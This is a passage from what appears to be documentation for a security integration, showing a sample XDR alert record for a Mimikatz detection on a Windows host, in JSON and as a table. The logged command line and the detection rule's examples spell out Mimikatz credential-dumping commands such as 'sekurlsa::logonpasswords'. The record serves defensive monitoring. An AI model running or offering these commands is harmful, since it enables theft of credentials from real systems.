                    "id": "event://priv:scwx.process:96072:1770122037743:6d216924-4cb0-5810-9570-8b48b81aa314"
                },
                {
                    "event_data": {
                        "alerts_resource_id": [
                            "alert://priv:microsoft-atp-normalizer:96072:1770122215923:82d7e8c3-444f-5255-a99a-c673605c4a9e",
                            "alert://priv:microsoft-atp-normalizer:96072:1770295143417:7cb19718-2c9b-51a5-9ca9-939376e819ea",
                            "alert://priv:event-filter:96072:1770295158089:3a1bc23f-9afa-56bb-ae4d-ef24088df99b",
                            "alert://priv:event-filter:96072:1769776741055:0f3f9453-e683-5fce-bc97-2ea947701417",
                            "alert://priv:event-filter:96072:1770295158089:1a44985c-bc99-5522-aaa8-4fdaa1a5cdee",
                            "alert://priv:event-filter:96072:1769776741055:90924b2c-2bd2-5ebe-962b-b27bfa4ea930",
                            "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
                            "alert://priv:microsoft-atp-normalizer:96072:1770295269050:8d5785f4-2fdc-5f5b-8f44-bd0e227e4298",
                            "alert://priv:microsoft-atp-normalizer:96072:1770122493392:af7f112a-38e9-5416-911c-33b8e68684c4",
                            "alert://priv:microsoft-atp-normalizer:96072:1770295433079:d6028435-3086-5b9a-a7e1-8ce72b425962"
                        ],
                        "commandline": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "computer": {
                            "domain": "sci.local",
                            "name": "sro-ki04",
                            "original_name": "sro-ki04"
                        },
                        "computer_name": "sro-ki04",
                        "enrichSummary": "\"mimikatz.exe\" privilege::debug sekurlsa::logonpasswords exit",
                        "event_time_fidelity": "MICRO",
                        "event_time_usec": "1770294838183690",
                        "host_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "host_program": {
                            "access_time_usec": "1727682569786547",
                            "basename": "mimikatz.exe",
                            "create_time_usec": "1727682569786547",
                            "file_hash": {
                                "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                                "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                                "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                            },
                            "mod_time_us": "1727682569786547",
                            "path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                            "size": "1350048"
                        },
                        "image_path": "C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe",
                        "ingest": {
                            "availability_time_usec": "1770295156374952",
                            "normalizer_source": "INTERNAL",
                            "product": {
                                "category": [
                                    "ENDPOINT"
                                ],
                                "name": "DEFENDER",
                                "vendor": "MICROSOFT"
                            },
                            "transport": "AZURE_EVENT_HUB"
                        },
                        "ingest_time_usec": "1770295439234065",
                        "name": "mimikatz.exe",
                        "normalizer": "microsoft-atp-normalizer",
                        "original_data": "{\"time\":\"2026-02-05T12:42:11.7890349Z\",\"tenantId\":\"00000000-0000-0000-0000-000000000001\",\"operationName\":\"Publish\",\"category\":\"AdvancedHunting-AlertEvidence\",\"_TimeReceivedBySvc\":\"2026-02-05T12:42:11.7560000Z\",\"properties\":{\"Timestamp\":\"2026-02-05T12:33:58.2753093Z\",\"AlertId\":\"da26dc44b6-3b0c-4b4a-91b0-a1f5cc7d0aac_1\",\"EntityType\":\"Process\",\"EvidenceRole\":\"Related\",\"SHA1\":\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\",\"SHA256\":\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\",\"RemoteIP\":null,\"LocalIP\":null,\"RemoteUrl\":null,\"AccountName\":null,\"AccountDomain\":null,\"AccountSid\":null,\"AccountObjectId\":null,\"DeviceId\":null,\"ThreatFamily\":null,\"EvidenceDirection\":null,\"AdditionalFields\":\"{\\\"ProcessId\\\":\\\"7260\\\",\\\"CommandLine\\\":\\\"\\\\\\\"mimikatz.exe\\\\\\\" privilege::debug sekurlsa::logonpasswords exit\\\",\\\"ElevationToken\\\":\\\"Default\\\",\\\"CreationTimeUtc\\\":\\\"2026-02-05T12:33:58.1836907Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"2\\\",\\\"Directory\\\":\\\"C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi\\\",\\\"Name\\\":\\\"mimikatz.exe\\\",\\\"Host\\\":{\\\"$id\\\":\\\"3\\\",\\\"DnsDomain\\\":\\\"sci.local\\\",\\\"HostName\\\":\\\"sro-ki04\\\",\\\"NetBiosName\\\":\\\"sro-ki04.sci.local\\\",\\\"OSFamily\\\":\\\"Windows\\\",\\\"OSVersion\\\":\\\"10.0\\\",\\\"IsDomainJoined\\\":true,\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-05T12:42:10.8695415Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-05T12:42:10.8695415Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"Asset\\\":true,\\\"DetailedRoles\\\":[\\\"PrimaryDevice\\\"],\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"host\\\",\\\"LeadingHost\\\":true,\\\"Role\\\":0,\\\"MachineId\\\":\\\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\\\",\\\"MachineIdType\\\":3,\\\"HostMachineId\\\":null,\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":false,\\\"MergeByKey\\\":\\\"xp8MwzuFesfpmQ1HPVhlEk9tgH8=\\\",\\\"MergeByKeyHex\\\":\\\"C69F0CC33B857AC7E9990D473D5865124F6D807F\\\"},\\\"SizeInBytes\\\":1350048,\\\"FileHashes\\\":[{\\\"$id\\\":\\\"4\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"5\\\",\\\"Algorithm\\\":\\\"MD5\\\",\\\"Value\\\":\\\"f4e36ed080e6ea1e4537a4d09bd54b64\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"6\\\",\\\"Algorithm\\\":\\\"SHA256\\\",\\\"Value\\\":\\\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\\\",\\\"Type\\\":\\\"filehash\\\"}],\\\"CreatedTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"Type\\\":\\\"file\\\",\\\"LsHash\\\":\\\"efdff97f5f5d55f6bfdea657db9ad957eeda67fd69a975ed6e6ebbfefda7575d957f9a66b9fa9aa6b569aaaae97eee95695d6fb67effeff6765f5bd5a6dbaba7\\\",\\\"IsPe\\\":true,\\\"LastAccessTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"LastWriteTimeUtc\\\":\\\"2024-09-30T07:49:29.7865476Z\\\",\\\"Publisher\\\":\\\"gentilkiwi (Benjamin DELPY)\\\",\\\"KnownPrevalence\\\":2,\\\"FirstSeen\\\":\\\"2024-10-12T08:34:55.5252361\\\"},\\\"Account\\\":{\\\"$id\\\":\\\"7\\\",\\\"Name\\\":\\\"tom.wall\\\",\\\"NTDomain\\\":\\\"SCI\\\",\\\"UPNSuffix\\\":\\\"smithscogwheels.com\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"Sid\\\":\\\"S-1-5-21-46304808-4088984431-2626083411-4998\\\",\\\"AadUserId\\\":\\\"00000000-0000-0000-0000-000000000002\\\",\\\"IsDomainJoined\\\":true,\\\"Asset\\\":true,\\\"Type\\\":\\\"account\\\",\\\"UserPrincipalName\\\":\\\"user4@example.com\\\",\\\"Role\\\":0},\\\"ParentProcess\\\":{\\\"$id\\\":\\\"8\\\",\\\"ProcessId\\\":\\\"2728\\\",\\\"CommandLine\\\":\\\"\\\\\\\"powershell.EXE\\\\\\\" -ExecutionPolicy unrestricted -File C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi.ps1\\\",\\\"CreationTimeUtc\\\":\\\"2026-02-05T12:33:56.4873894Z\\\",\\\"ImageFile\\\":{\\\"$id\\\":\\\"9\\\",\\\"Directory\\\":\\\"C:\\\\\\\\Windows\\\\\\\\System32\\\\\\\\WindowsPowerShell\\\\\\\\v1.0\\\",\\\"Name\\\":\\\"powershell.exe\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"SizeInBytes\\\":448000,\\\"FileHashes\\\":[{\\\"$id\\\":\\\"10\\\",\\\"Algorithm\\\":\\\"SHA1\\\",\\\"Value\\\":\\\"6cbce4a295c163791b60fc23d285e6d84f28ee4c\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"11\\\",\\\"Algorithm\\\":\\\"MD5\\\",\\\"Value\\\":\\\"7353f60b1739074eb17c5f4dddefe239\\\",\\\"Type\\\":\\\"filehash\\\"},{\\\"$id\\\":\\\"12\\\",\\\"Algorithm\\\":\\\"SHA256\\\",\\\"Value\\\":\\\"de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c\\\",\\\"Type\\\":\\\"filehash\\\"}],\\\"CreatedTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"Type\\\":\\\"file\\\",\\\"LsHash\\\":\\\"efebfeafdbd65a5eaba9a55f979aa95f9e6576b95fb5b5deff7bf66f9f56a65ee57f9fd5aafa5fa5a57f9e96fa6fffa9699f5fa5a5eeaff7b55e5fda659f5f66\\\",\\\"IsPe\\\":true,\\\"LastAccessTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"LastWriteTimeUtc\\\":\\\"2018-09-15T07:14:14.4547673Z\\\",\\\"Publisher\\\":\\\"Microsoft Corporation\\\",\\\"KnownPrevalence\\\":979675,\\\"FirstSeen\\\":\\\"2024-08-14T11:59:31.8693523\\\"},\\\"Account\\\":{\\\"$id\\\":\\\"13\\\",\\\"Name\\\":\\\"tom.wall\\\",\\\"NTDomain\\\":\\\"SCI\\\",\\\"UPNSuffix\\\":\\\"smithscogwheels.com\\\",\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"Sid\\\":\\\"S-1-5-21-46304808-4088984431-2626083411-4998\\\",\\\"AadUserId\\\":\\\"00000000-0000-0000-0000-000000000002\\\",\\\"IsDomainJoined\\\":true,\\\"Asset\\\":true,\\\"Type\\\":\\\"account\\\",\\\"UserPrincipalName\\\":\\\"user4@example.com\\\",\\\"Role\\\":0},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-02-05T12:33:56.4873894Z\\\",\\\"Type\\\":\\\"process\\\"},\\\"Host\\\":{\\\"$ref\\\":\\\"3\\\"},\\\"CreatedTimeUtc\\\":\\\"2026-02-05T12:33:58.1836907Z\\\",\\\"RemediationProviders\\\":[{\\\"RemediationState\\\":\\\"Active\\\",\\\"RemediationDate\\\":\\\"2026-02-05T12:42:10.8695415Z\\\",\\\"Type\\\":\\\"remediation-provider\\\"}],\\\"LastRemediationState\\\":\\\"Active\\\",\\\"ThreatAnalysisSummary\\\":[{\\\"AnalyzersResult\\\":[],\\\"Verdict\\\":\\\"Suspicious\\\",\\\"AnalysisDate\\\":\\\"2026-02-05T12:42:10.8695415Z\\\"}],\\\"LastVerdict\\\":\\\"Suspicious\\\",\\\"RbacScopes\\\":{\\\"ScopesPerType\\\":{\\\"MachineGroupIds\\\":{\\\"Mode\\\":\\\"Any\\\",\\\"Scopes\\\":[\\\"324\\\"]},\\\"Workloads\\\":{\\\"Mode\\\":\\\"All\\\",\\\"Scopes\\\":[\\\"Mdatp\\\"]}}},\\\"Type\\\":\\\"process\\\",\\\"ReferenceId\\\":\\\"15542af7-bd35-43ad-8f7b-1b2de6fc0436:f6e84eb74a78\\\",\\\"DetectionStatus\\\":\\\"Detected\\\",\\\"SuspicionLevel\\\":\\\"Suspicious\\\",\\\"IsIoc\\\":true,\\\"Role\\\":1,\\\"MergeByKey\\\":\\\"O6k0i24l+UAoMgzUQU3KEnfAMz0=\\\",\\\"MergeByKeyHex\\\":\\\"3BA9348B6E25F94028320CD4414DCA1277C0333D\\\"}\",\"MachineGroup\":null,\"NetworkMessageId\":null,\"ServiceSource\":\"Microsoft Defender for Endpoint\",\"FileName\":\"mimikatz.exe\",\"FolderPath\":\"C:\\\\Users\\\\tom.wall\\\\Documents\\\\mim\\\\mimi\",\"ProcessCommandLine\":\"\\\"mimikatz.exe\\\" privilege::debug sekurlsa::logonpasswords exit\",\"EmailSubject\":null,\"ApplicationId\":null,\"Application\":null,\"DeviceName\":null,\"FileSize\":1350048,\"RegistryKey\":null,\"RegistryValueName\":null,\"RegistryValueData\":null,\"AccountUpn\":null,\"OAuthApplicationId\":null,\"Categories\":\"[\\\"SuspiciousActivity\\\"]\",\"Title\":\"Potential human-operated malicious activity\",\"AttackTechniques\":\"\",\"DetectionSource\":\"EDR\",\"Severity\":\"High\",\"CloudResource\":null,\"CloudPlatform\":\"\",\"ResourceType\":null,\"ResourceID\":null,\"SubscriptionId\":\"\"},\"Tenant\":\"DefaultTenant\"}",
                        "os": {
                            "metaos": "METAOS_WINDOWS",
                            "os": "OS_WINDOWS"
                        },
                        "parent_commandline": "\"powershell.EXE\" -ExecutionPolicy unrestricted -File C:\\Users\\tom.wall\\Documents\\mim\\mimi.ps1",
                        "parent_create_time_usec": "1770294836487389",
                        "parent_image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "parent_name": "powershell.exe",
                        "parent_process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:2728:1770294836487389",
                        "parent_process_id": "2728",
                        "parent_timewindow": "1770294836487389",
                        "parent_windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998",
                        "process_correlation_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478:7260:1770294838183690",
                        "process_create_time_usec": "1770294838183690",
                        "process_id": "7260",
                        "process_timewindow": "1770294838183690",
                        "program_hash": {
                            "md5": "f4e36ed080e6ea1e4537a4d09bd54b64",
                            "sha1": "03af176f4d8c878fbc43d9c5f00ba0153e4e9aad",
                            "sha256": "81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b"
                        },
                        "resource_id": "event://priv:scwx.process:96072:1770294838183:0aeb5445-9d0d-5b96-ae83-0d8b3130f3b5",
                        "sensor_cpe": "cpe:2.3:a:microsoft:atp:*:*:*:*:*:*:*:*",
                        "sensor_id": "75d59114a4a74bff1faf9fb0f66aae97b7ff0478",
                        "sensor_tenant": "00000000-0000-0000-0000-000000000001",
                        "sensor_type": "ENDPOINT_MICROSOFT_ATP",
                        "tenant_id": "96072",
                        "user": {
                            "domain": "SCI",
                            "name": "tom.wall",
                            "original_name": "tom.wall"
                        },
                        "username": "tom.wall",
                        "visibility": "PRIVATE",
                        "windows_sid": "S-1-5-21-46304808-4088984431-2626083411-4998"
                    },
                    "id": "event://priv:scwx.process:96072:1770294838183:0aeb5445-9d0d-5b96-ae83-0d8b3130f3b5"
                }
            ],
            "id": "alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8",
            "investigation_ids": [
                {
                    "id": "375d0b2a-f805-43d6-b29c-98d7439e20a3"
                },
                {
                    "id": "c4d2df05-6707-46e9-b45d-3b7118992097"
                }
            ],
            "metadata": {
                "confidence": 1,
                "created_at": {
                    "seconds": 1769776741
                },
                "creator": {
                    "detector": {
                        "detector_id": "app:event-filter",
                        "version": "v0.36.11"
                    },
                    "rule": {
                        "rule_id": "30753ea3-5172-4914-8590-39742f58dd15",
                        "version": "sha1=d61a7e2aee66b97d79a7ae4f9f5e2b20f0dec84a-1740588683"
                    }
                },
                "description": "A process event associated with a command line argument for the Mimikatz credential theft and lateral movement tool was identified. The presence of this activity may indicate that threat actors are attempting to steal credentials from this system.\n\nExamples\n> mimikatz.exe sekurlsa::logonpasswords\n> mimikatz.exe sekurlsa::minidump\n> mimikatz.exe sekurlsa::wdigest",
                "engine": {
                    "name": "app:event-filter"
                },
                "severity": 0.99,
                "title": "Mimikatz Activity - sekurlsa"
            },
            "resolution_reason": "Investigation closed in Taegis XDR with status: CLOSED_INCONCLUSIVE\n\nTaegis XDR close reason: Closed from Cortex XSOAR docs test",
            "sensor_types": [
                "ENDPOINT_MICROSOFT_ATP"
            ],
            "status": "OTHER",
            "suppressed": false,
            "suppression_rules": null,
            "tenant_id": "96072",
            "url": "https://ctpx.secureworks.com/alerts/alert:%2F%2Fpriv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8"
        }
    }
}
```

#### Human Readable Output

>### Taegis Alerts
>
>|attack_technique_ids|entities|event_ids|id|investigation_ids|metadata|resolution_reason|sensor_types|status|suppressed|tenant_id|url|
>|---|---|---|---|---|---|---|---|---|---|---|---|
>| T1003,<br/>T1550.002 | entities: computerName:sro-ki04.sci.local,<br/>fileMd5:f4e36ed080e6ea1e4537a4d09bd54b64,<br/>fileName:mimikatz.exe,<br/>fileName:powershell.exe,<br/>fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad,<br/>fileSha256:81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b,<br/>hostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478,<br/>hostName:sro-ki04.sci.local,<br/>hostNameAndHostId:sro-ki04.sci.local:75d59114a4a74bff1faf9fb0f66aae97b7ff0478,<br/>hostNameAndHostIpAddress:sro-ki04.sci.local:172.16.23.15,<br/>hostNameAndHostIpAddress:sro-ki04.sci.local:fe80::5a37:5a85:cc06:74b4,<br/>programMd5:f4e36ed080e6ea1e4537a4d09bd54b64,<br/>programSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad,<br/>programSha256:81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b,<br/>sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478,<br/>sensorId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478,<br/>sensorType:ENDPOINT_MICROSOFT_ATP,<br/>userName:sci\tom.wall<br/>relationships: {'from_entity': 'computerName:sro-ki04.sci.local', 'relationship': 'isAlso', 'to_entity': 'sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478'},<br/>{'from_entity': 'fileName:mimikatz.exe', 'relationship': 'executedOn', 'to_entity': 'sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478'},<br/>{'from_entity': 'fileName:powershell.exe', 'relationship': 'executes', 'to_entity': 'fileName:mimikatz.exe'},<br/>{'from_entity': 'fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad', 'relationship': 'isAlso', 'to_entity': 'fileName:mimikatz.exe'},<br/>{'from_entity': 'fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad', 'relationship': 'executedOn', 'to_entity': 'sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478'},<br/>{'from_entity': 'hostName:sro-ki04.sci.local', 'relationship': 'is', 'to_entity': 'ipAddress:172.16.23.15'},<br/>{'from_entity': 'hostName:sro-ki04.sci.local', 'relationship': 'is', 'to_entity': 'ipAddress:fe80::5a37:5a85:cc06:74b4'},<br/>{'from_entity': 'hostName:sro-ki04.sci.local', 'relationship': 'is', 'to_entity': 'sensorHostId:75d59114a4a74bff1faf9fb0f66aae97b7ff0478'},<br/>{'from_entity': 'userName:sci\\tom.wall', 'relationship': 'executes', 'to_entity': 'fileSha1:03af176f4d8c878fbc43d9c5f00ba0153e4e9aad'} | {'id': 'event://priv:scwx.process:96072:1769776437500:48a1db8e-53d2-583b-87ee-56177811d6c4', 'event_data': {'alerts_resource_id': ['alert://priv:microsoft-atp-normalizer:96072:1769430998895:4f7823a9-2b48-5747-89a5-d5985a7d94e3', 'alert://priv:microsoft-atp-normalizer:96072:1769776729673:a3b6d600-96a5-59f1-935c-0054c48e1c31', 'alert://priv:event-filter:96072:1769776741055:8423be6b-a70d-5a9f-a8ae-f9477c3eaea8', 'alert://priv:event-filter:96072:1769776741055:90924b2c-2bd2-5ebe-962b-b27bfa4ea930', 'alert://priv:event-filter:96072:1769776741055:5694a1b2-7314-5445-8a26-fef872f34295', 'alert://priv:event-filter:96072:1769776741055:cc09cb59-9821-556c-8415-93c01ded7db4', 'alert://priv:event-filter:96072:1769776741055:0f3f9453-e683-5fce-bc97-2ea947701417', 'alert://priv:microsoft-atp-normalizer:96072:1769776881242:983d730d-d44d-5ef3-8cf2-7d393d75d4f7', 'alert://priv:microsoft-atp-normalizer:96072:1769431283261:522d19c2-d559-5717-903a-099ceee9063b'], 'commandline': '"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit', 'computer': {'domain': 'sci.local', 'name': 'sro-ki04', 'original_name': 'sro-ki04'}, 'computer_name': 'sro-ki04', 'enrichSummary': '"mimikatz.exe" privilege::debug sekurlsa::logonpasswords exit', 'event_time_fidelity': 'MICRO', 'event_time_usec': '1769776437500775', 'host_id': '75d59114a4a74bff1faf9fb0f66aae97b7ff0478', 'host_program': {'access_time_usec': '1727682569786547', 'basename': 'mimikatz.exe', 'create_time_usec': '1727682569786547', 'file_hash': {'md5': 'f4e36ed080e6ea1e4537a4d09bd54b64', 'sha1': '03af176f4d8c878fbc43d9c5f00ba0153e4e9aad', 'sha256': '81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b'}, 'mod_time_us': '1727682569786547', 'path': 'C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe', 'size': '1350048'}, 'image_path': 'C:\\Users\\tom.wall\\Documents\\mim\\mimi\\mimikatz.exe', 'ingest': {'availability_time_usec': '1769776739980395', 'normalizer_source': 'INTERNAL', 'product': {'category': ['ENDPOINT'], 'name': 'DEFENDER', 'vendor': 'MICROSOFT'}, 'transport': 'AZURE_EVENT_HUB'}, 'ingest_time_usec': '1769776820467315', 'name': 'mimikatz.exe', 'normalizer': 'microsoft-atp-normalizer', 'original_data': '{"time":"2026-01-30T12:39:14.1298556Z","tenantId":"00000000-0000-0000-0000-000000000001","operationName":"Publish","category":"AdvancedHunting-AlertEvidence","_TimeReceivedBySvc":"2026-01-30T12:39:14.0870000Z","properties":{"Timestamp":"2026-01-30T12:36:31.61912Z","AlertId":"da9adcd083-39f9-42be-a532-57bb9e4266f3_1","EntityType":"Process","EvidenceRole":"Related","SHA1":"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad","SHA256":"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b","RemoteIP":null,"LocalIP":null,"RemoteUrl":null,"AccountName":null,"AccountDomain":null,"AccountSid":null,"AccountObjectId":null,"DeviceId":null,"ThreatFamily":null,"EvidenceDirection":null,"AdditionalFields":"{\\"ProcessId\\":\\"5076\\",\\"CommandLine\\":\\"\\\\\\"mimikatz.exe\\\\\\" privilege::debug sekurlsa::logonpasswords exit\\",\\"ElevationToken\\":\\"Default\\",\\"CreationTimeUtc\\":\\"2026-01-30T12:33:57.5007753Z\\",\\"ImageFile\\":{\\"$id\\":\\"2\\",\\"Directory\\":\\"C:\\\\\\\\Users\\\\\\\\tom.wall\\\\\\\\Documents\\\\\\\\mim\\\\\\\\mimi\\",\\"Name\\":\\"mimikatz.exe\\",\\"Host\\":{\\"$id\\":\\"3\\",\\"DnsDomain\\":\\"sci.local\\",\\"HostName\\":\\"sro-ki04\\",\\"NetBiosName\\":\\"sro-ki04.sci.local\\",\\"OSFamily\\":\\"Windows\\",\\"OSVersion\\":\\"10.0\\",\\"IsDomainJoined\\":true,\\"IpInterfaces\\":[{\\"$id\\":\\"4\\",\\"Address\\":\\"172.16.23.15\\",\\"Type\\":\\"ip\\"},{\\"$id\\":\\"5\\",\\"Address\\":\\"fe80::5a37:5a85:cc06:74b4\\",\\"Type\\":\\"ip\\"},{\\"$id\\":\\"6\\",\\"Address\\":\\"127.0.0.1\\",\\"Type\\":\\"ip\\"},{\\"$id\\":\\"7\\",\\"Address\\":\\"::1\\",\\"Type\\":\\"ip\\"}],\\"RemediationProviders\\":[{\\"RemediationState\\":\\"Active\\",\\"RemediationDate\\":\\"2026-01-30T12:39:12.5204348Z\\",\\"Type\\":\\"remediation-provider\\"}],\\"LastRemediationState\\":\\"Active\\",\\"ThreatAnalysisSummary\\":[{\\"AnalyzersResult\\":[],\\"Verdict\\":\\"Suspicious\\",\\"AnalysisDate\\":\\"2026-01-30T12:39:12.5204348Z\\"}],\\"LastVerdict\\":\\"Suspicious\\",\\"Asset\\":true,\\"DetailedRoles\\":[\\"PrimaryDevice\\"],\\"RbacScopes\\":{\\"ScopesPerType\\":{\\"MachineGroupIds\\":{\\"Mode\\":\\"Any\\",\\"Scopes\\":[\\"324\\"]},\\"Workloads\\":{\\"Mode\\":\\"All\\",\\"Scopes\\":[\\"Mdatp\\"]}}},\\"Type\\":\\"host\\",\\"LeadingHost\\":true,\\"Role\\":0,\\"MachineId\\":\\"75d59114a4a74bff1faf9fb0f66aae97b7ff0478\\",\\"MachineIdType\\":3,\\"HostMachineId\\":null,\\"DetectionStatus\\":\\"Detected\\",\\"SuspicionLevel\\":\\"Suspicious\\",\\"EnrichmentType\\":\\"MachineIpInterfacesEnrichment\\",\\"IsIoc\\":false,\\"MergeByKey\\":\\"xp8MwzuFesfpmQ1HPVhlEk9tgH8=\\",\\"MergeByKeyHex\\":\\"C69F0CC33B857AC7E9990D473D5865124F6D807F\\"},\\"SizeInBytes\\":1350048,\\"FileHashes\\":[{\\"$id\\":\\"8\\",\\"Algorithm\\":\\"SHA1\\",\\"Value\\":\\"03af176f4d8c878fbc43d9c5f00ba0153e4e9aad\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"9\\",\\"Algorithm\\":\\"MD5\\",\\"Value\\":\\"f4e36ed080e6ea1e4537a4d09bd54b64\\",\\"Type\\":\\"filehash\\"},{\\"$id\\":\\"10\\",\\"Algorithm\\":\\"SHA256\\",\\"Value\\":\\"81027e82ed224ca43c939b8df5f99bf13e9d2191b177ae4d339075930ab2bb5b\\",\\"Type\\":\\"filehash\\"}],\\"CreatedTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"Type\\":\\"file\\",\\"LsHash\\":\\"efdff97f5f5d55f6bfdea657db9ad957eeda67fd69a975ed6e6ebbfefda7575d957f9a66b9fa9aa6b569aaaae97eee95695d6fb67effeff6765f5bd5a6dbaba7\\",\\"IsPe\\":true,\\"LastAccessTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"LastWriteTimeUtc\\":\\"2024-09-30T07:49:29.7865476Z\\",\\"Publisher\\":\\"gentilkiwi (Benjamin DELPY)\\",\\"KnownPrevalence\\":2,\\"FirstSeen\\":\\"2024-10-12T08:34:55.5252361\\"},\\"Account\\":{\\"$id\\":\\"11\\",\\"InventoryIdentityId\\":\\"User_00000000-0000-0000-0000-000000000001_00000000-0000-0000-0000-000000000003\\",\\"Name\\":\\"tom.wall\\",\\"NTDomain\\":\\"SCI\\",\\"UPNSuffix\\":\\"smithscogwheels.com\\",\\"Host\\":{\\"$ref\\":\\"3\\"},\\"Sid\\":\\"S-1-5-21-46304808-4088984431-2626083411-4998\\",\\"AadUserId\\":\\"00000000-0000-0000-0000-000000000002\\",\\"IsDomainJoined\\":true,\\"DisplayName\\":\\"Tom Wall\\",\\"RemediationProviders\\":[{\\"RemediationState\\":\\"Active\\",\\"RemediationDate\\":\\"2026-01-30T12:39:12.5204348Z\\",\\"Type\\":\\"remediation-provider\\"}],\\"LastRemediationState\\":\\"Active\\",\\"ThreatAnalysisSummary\\":[{\\"AnalyzersResult\\":[],\\"Verdict\\":\\"Suspicious\\",\\"AnalysisDate\\":\\"2026-01-30T12:39:12.5204348Z\\"}],\\"LastVerdict\\":\\"Suspicious\\",\\"Asset\\":true,\\"RbacScopes\\":{\\"ScopesPerType\\":{\\"MachineGroupIds\\":{\\"Mode\\":\\"Any\\",\\"Scopes\\":[\\"324\\"]},\\"Workloads\\":{\\"Mode\\":\\"All\\",\\"Scopes\\":[\\"Mdatp\\"]}}},\\"Type\\":\\"account\\",\\"UserPrincipalName\\":\\"user4@example.com\\",\\"Role\\":0,\\"ReferenceId\\":\\"61df3053-6f47-47d4-b376-75e2038e6bcd:362e1e26b3fc\\",\\"DetectionStatus\\":\\"Detected\\",\\"SuspicionLevel\\":\\"Suspicious\\",\\"IsIoc\\":true,\\"MergeByKey\\":\\"8QrcYFpmqKqUo7xC/CbNsN3O0Sc=\\",\\"MergeByKeyHex\\":\\"F10ADC605A66A8AA94A3BC42FC26CDB0DDCED127\\"},\\"ParentProcess\\":{\\"$id\\":\\"12\\",\\"ProcessId\\":\\"3648\\",\\"CreationTimeUtc\\":\\"2026-01-30T12:33:56.4412515Z\\",\\"ImageFile\\":{\\"$id\\":\\"13\\",\\"Directory\\":\\"\\\\\\\\Device\\\\\\\\HarddiskVolume1\\\\\\\\Windows\\\\